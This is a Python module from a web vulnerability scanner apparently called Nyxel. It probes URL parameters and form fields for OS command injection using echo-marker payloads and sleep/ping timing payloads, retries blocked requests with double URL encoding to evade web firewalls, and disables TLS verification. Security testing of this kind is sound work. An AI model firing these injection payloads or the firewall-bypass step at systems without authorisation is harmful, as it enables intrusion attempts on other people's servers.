"""
OS Command Injection Tester Module for Nyxel.

Tests URL/form parameters for command injection: does attacker-controlled
input reach a shell invocation on the server (os.system/exec/subprocess with
shell=True, Runtime.exec with a shell wrapper, backticks in a script, etc.)?

Two independent detection techniques, same confidence split as
ssrf_tester.py and sqli_scanner.py use for their own confirmed/probabilistic
findings:

  1. Marker-based (Critical, confirmed): inject a shell metacharacter
     sequence that, if executed, prints a fresh random marker via `echo`.
     A hit requires the marker to appear in the response AND the literal
     injected payload text to NOT appear — an app that merely reflects
     unmodified input (e.g. a search results page echoing "no results for:
     <input>") would show the marker bundled together with the semicolons/
     pipes around it, which this guard rejects. Only a server that actually
     handed the string to a shell (consuming the metacharacters, leaving
     just the echoed marker) passes.

  2. Time-based blind (High, confirmed with a second independent request):
     for parameters that don't echo output at all, inject a `sleep`/`ping`
     payload and compare response latency against a measured per-URL
     baseline, the same baseline-latency + absolute-floor + repeat-to-
     confirm pattern sqli_scanner.py's _test_time_based uses for blind SQLi.
"""

import sys
import os
import random
import string
import time
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


def _random_marker() -> str:
    """Fresh per-request marker -- never reused, so a hit can only be this
    specific request's own injected echo, not a cached/static page fragment."""
    return "dbascmdi" + "".join(random.choices(string.digits, k=10))


# (os_label, payload_template) -- "{marker}" is substituted per request.
MARKER_PAYLOAD_TEMPLATES = [
    ("Unix ;", "; echo {marker} ;"),
    ("Unix |", "| echo {marker}"),
    ("Unix &&", "&& echo {marker}"),
    ("Unix backtick", "`echo {marker}`"),
    ("Unix $()", "$(echo {marker})"),
    ("Windows &", "& echo {marker} & "),
    ("Windows |", "| echo {marker}"),
]


class CommandInjectionTesterModule(BaseModule):
    """
    Module: Command Injection Tester.
    Tests URL/form parameters for OS command injection via marker-based
    (output) detection and time-based blind detection.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("cmdi_timeout", 10)
        self.time_delay = self.config.get("cmdi_time_delay", 6)
        self.time_threshold = self.config.get("cmdi_time_threshold", 5)
        self.session = self.get_http_session()

    @property
    def display_name(self):
        return "Command Injection Tester"

    def _time_payloads(self):
        """(os_label, payload) pairs built from the configured delay -- kept
        as a method rather than a module-level constant since the delay is
        configurable per scan (self.time_delay)."""
        d = self.time_delay
        ping_count = d + 1  # Windows ping's first reply is near-instant; N count ~= N-1s of delay.
        return [
            ("Unix ;", f"; sleep {d} ;"),
            ("Unix |", f"| sleep {d}"),
            ("Unix &&", f"&& sleep {d}"),
            ("Unix backtick", f"`sleep {d}`"),
            ("Unix $()", f"$(sleep {d})"),
            ("Windows &", f"& ping -n {ping_count} 127.0.0.1 & "),
            ("Windows |", f"| ping -n {ping_count} 127.0.0.1"),
        ]

    def _timed_get(self, url, timeout):
        """Issue a GET and return (response_or_None, elapsed_seconds)."""
        start = time.time()
        try:
            resp = self.session.get(url, timeout=timeout, verify=False)
            return resp, time.time() - start
        except requests.RequestException:
            return None, time.time() - start

    def _test_marker_url(self, base_url, params, baseline_text=""):
        findings = []
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""
            for os_label, template in MARKER_PAYLOAD_TEMPLATES:
                marker = _random_marker()
                payload = template.format(marker=marker)
                test_params = params.copy()
                test_params[param_name] = [original_value + payload]
                parsed = urlparse(base_url)
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                except requests.RequestException:
                    continue

                if resp.status_code in (403, 406):
                    bypass_payload = self.apply_waf_bypass(original_value + payload, "double_url")
                    test_params[param_name] = [bypass_payload]
                    test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                    try:
                        resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                    except requests.RequestException:
                        continue

                if marker in resp.text and payload not in resp.text and marker not in baseline_text:
                    finding = {
                        "type": "marker_based",
                        "parameter": param_name,
                        "payload": payload,
                        "os": os_label,
                        "url": test_url,
                    }
                    findings.append(finding)

                    req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                    self.log_poc_event(
                        "Command_Injection", req_data,
                        f"OS command injection in param '{param_name}' — injected marker was executed "
                        f"and its output reflected in the response ({os_label})",
                        severity="Critical"
                    )
                    break  # one confirmed hit per param is definitive
        return findings

    def _test_time_based_url(self, base_url, params, baseline_elapsed=0.5):
        findings = []
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""
            for os_label, payload in self._time_payloads():
                test_params = params.copy()
                test_params[param_name] = [original_value + payload]
                parsed = urlparse(base_url)
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                req_timeout = self.req_timeout + self.time_delay + 2

                resp, elapsed = self._timed_get(test_url, req_timeout)

                if resp is not None and resp.status_code in (403, 406):
                    bypass_payload = self.apply_waf_bypass(original_value + payload, "double_url")
                    test_params[param_name] = [bypass_payload]
                    test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                    resp, elapsed = self._timed_get(test_url, req_timeout)

                # Same double-guard as sqli_scanner._test_time_based: the delay
                # must exceed baseline-plus-expected-delay (minus a small
                # margin) AND clear an absolute floor, so one slow endpoint
                # alone can't pass.
                delay_threshold = baseline_elapsed + self.time_delay - 1.0
                if elapsed >= delay_threshold and elapsed >= self.time_threshold:
                    _, confirm_elapsed = self._timed_get(test_url, req_timeout)
                    if not (confirm_elapsed >= delay_threshold and confirm_elapsed >= self.time_threshold):
                        continue  # one-off jitter, not a real injection

                    finding = {
                        "type": "time_based",
                        "parameter": param_name,
                        "payload": payload,
                        "os": os_label,
                        "response_time_seconds": round(elapsed, 2),
                        "confirmed_response_time_seconds": round(confirm_elapsed, 2),
                        "url": test_url,
                    }
                    findings.append(finding)

                    req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                    self.log_poc_event(
                        "Command_Injection_Time", req_data,
                        f"Time-based OS command injection in param '{param_name}' — {round(elapsed, 2)}s "
                        f"delay, confirmed at {round(confirm_elapsed, 2)}s ({os_label})",
                        severity="High"
                    )
                    break
        return findings

    def _test_marker_forms(self, url):
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action, method, base_data = form["action"], form["method"], form["base_data"]

            for field in form["testable_fields"]:
                for os_label, template in MARKER_PAYLOAD_TEMPLATES:
                    marker = _random_marker()
                    payload = template.format(marker=marker)
                    form_data = base_data.copy()
                    form_data[field] = form_data.get(field, "") + payload
                    try:
                        if method == "POST":
                            resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                        else:
                            resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                    except requests.RequestException:
                        continue

                    if marker in resp.text and payload not in resp.text:
                        finding = {
                            "type": "marker_based_form",
                            "field": field,
                            "payload": payload,
                            "os": os_label,
                            "url": action,
                            "method": method,
                        }
                        findings.append(finding)

                        req_data = {
                            "url": action, "method": method,
                            "headers": {"Content-Type": "application/x-www-form-urlencoded"} if method == "POST" else {},
                            "data": form_data,
                        }
                        self.log_poc_event(
                            "Command_Injection", req_data,
                            f"OS command injection in {method} form field '{field}' at {action} — injected "
                            f"marker was executed and reflected ({os_label})",
                            severity="Critical"
                        )
                        break
        return findings

    def _test_time_based_forms(self, url):
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action, method, base_data = form["action"], form["method"], form["base_data"]

            start = time.time()
            try:
                if method == "POST":
                    self.session.post(action, data=base_data, timeout=self.req_timeout, verify=False)
                else:
                    self.session.get(action, params=base_data, timeout=self.req_timeout, verify=False)
                baseline_elapsed = time.time() - start
            except requests.RequestException:
                baseline_elapsed = 0.5

            for field in form["testable_fields"]:
                for os_label, payload in self._time_payloads():
                    form_data = base_data.copy()
                    form_data[field] = form_data.get(field, "") + payload
                    req_timeout = self.req_timeout + self.time_delay + 2

                    start = time.time()
                    try:
                        if method == "POST":
                            self.session.post(action, data=form_data, timeout=req_timeout, verify=False)
                        else:
                            self.session.get(action, params=form_data, timeout=req_timeout, verify=False)
                    except requests.RequestException:
                        pass
                    elapsed = time.time() - start

                    delay_threshold = baseline_elapsed + self.time_delay - 1.0
                    if elapsed >= delay_threshold and elapsed >= self.time_threshold:
                        confirm_start = time.time()
                        try:
                            if method == "POST":
                                self.session.post(action, data=form_data, timeout=req_timeout, verify=False)
                            else:
                                self.session.get(action, params=form_data, timeout=req_timeout, verify=False)
                        except requests.RequestException:
                            pass
                        confirm_elapsed = time.time() - confirm_start

                        if not (confirm_elapsed >= delay_threshold and confirm_elapsed >= self.time_threshold):
                            continue

                        finding = {
                            "type": "time_based_form",
                            "field": field,
                            "payload": payload,
                            "os": os_label,
                            "response_time_seconds": round(elapsed, 2),
                            "confirmed_response_time_seconds": round(confirm_elapsed, 2),
                            "url": action,
                            "method": method,
                        }
                        findings.append(finding)

                        req_data = {"url": action, "method": method, "data": form_data}
                        self.log_poc_event(
                            "Command_Injection_Time", req_data,
                            f"Time-based OS command injection in {method} form field '{field}' at {action} — "
                            f"{round(elapsed, 2)}s delay, confirmed at {round(confirm_elapsed, 2)}s ({os_label})",
                            severity="High"
                        )
                        break
        return findings

    def run(self):
        print(f"    [Command Injection Tester] Starting OS command injection tests on {self.target}...")

        all_findings = {
            "marker_based": [],
            "time_based": [],
            "marker_based_forms": [],
            "time_based_forms": [],
            "summary": "",
        }

        urls_to_scan = [self.target]
        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)

        print(f"    [Command Injection Tester] Derived {len(urls_to_scan)} endpoint(s) for cmdi testing.")

        for url in urls_to_scan:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)

            start_baseline = time.time()
            try:
                baseline_resp = self.session.get(url, timeout=self.req_timeout, verify=False)
                baseline_elapsed = time.time() - start_baseline
                baseline_text = baseline_resp.text
            except Exception:
                baseline_elapsed = 0.5
                baseline_text = ""

            if params:
                print(f"    [Command Injection Tester] Testing parameters on: {url} "
                      f"(Baseline Latency: {round(baseline_elapsed, 2)}s)")
                all_findings["marker_based"].extend(self._test_marker_url(url, params, baseline_text=baseline_text))
                all_findings["time_based"].extend(self._test_time_based_url(url, params, baseline_elapsed=baseline_elapsed))

            all_findings["marker_based_forms"].extend(self._test_marker_forms(url))
            all_findings["time_based_forms"].extend(self._test_time_based_forms(url))

        total = (len(all_findings["marker_based"]) + len(all_findings["time_based"]) +
                 len(all_findings["marker_based_forms"]) + len(all_findings["time_based_forms"]))

        if total > 0:
            all_findings["summary"] = f"Found {total} potential OS command injection vulnerabilities"
            all_findings["vulnerable"] = True
        else:
            all_findings["summary"] = "No OS command injection vulnerabilities detected"
            all_findings["vulnerable"] = False

        self.session.close()
        self.results = all_findings
        return self.results
